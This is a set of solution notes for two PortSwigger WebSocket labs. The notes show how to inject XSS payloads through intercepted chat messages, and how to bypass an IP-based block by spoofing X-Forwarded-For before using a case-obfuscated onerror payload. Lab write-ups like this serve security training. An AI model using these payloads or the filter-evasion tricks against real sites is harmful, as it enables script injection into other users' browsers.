<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/websockets/lab-manipulating-messages-to-exploit-vulnerabilities):<br>Manipulating WebSocket messages to exploit vulnerabilities

</summary>

This online shop has a live chat feature implemented using [WebSockets](https://portswigger.net/web-security/websockets).<br>
Chat messages that you submit are viewed by a support agent in real time.<br>
To solve the lab, use a WebSocket message to trigger an `alert()` popup in the support agent's browser.

- Solution

    1. Go to *Live chat* and type a message. Before sending intercept the request.
    2. Edit *websocket-message* (**`ef`**), adding an [onerror XSS](https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html#img-onerror-and-javascript-alert-encode)
        ```
        {"message":"<img src=x onerror=alert(1)>"}
        ```
    3. Forward all requests (**`A`**).

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/websockets/lab-manipulating-handshake-to-exploit-vulnerabilities):<br>Manipulating the WebSocket handshake to exploit vulnerabilities

</summary>

- Solution
    
    1. `: set modify_headers /X-Forwarded-For/1.1.1.1`
        ```
        ```

    1. Go to live chat and try an XSS payload:
        ```
        <img src=1 onerror='alert(1);'>
        ```
    2. System will detect attack. Trying `X-Forwarded-For: 234` works.
    3. Set X-Forwarded-For header for everything request.
        ```
        : set modify_headers /X-Forwarded-For/1234
        ```
    4. Trying out obfuscated XSS:
        ```
        <img src=1 oNeRrOr=alert`1`;>

</details>
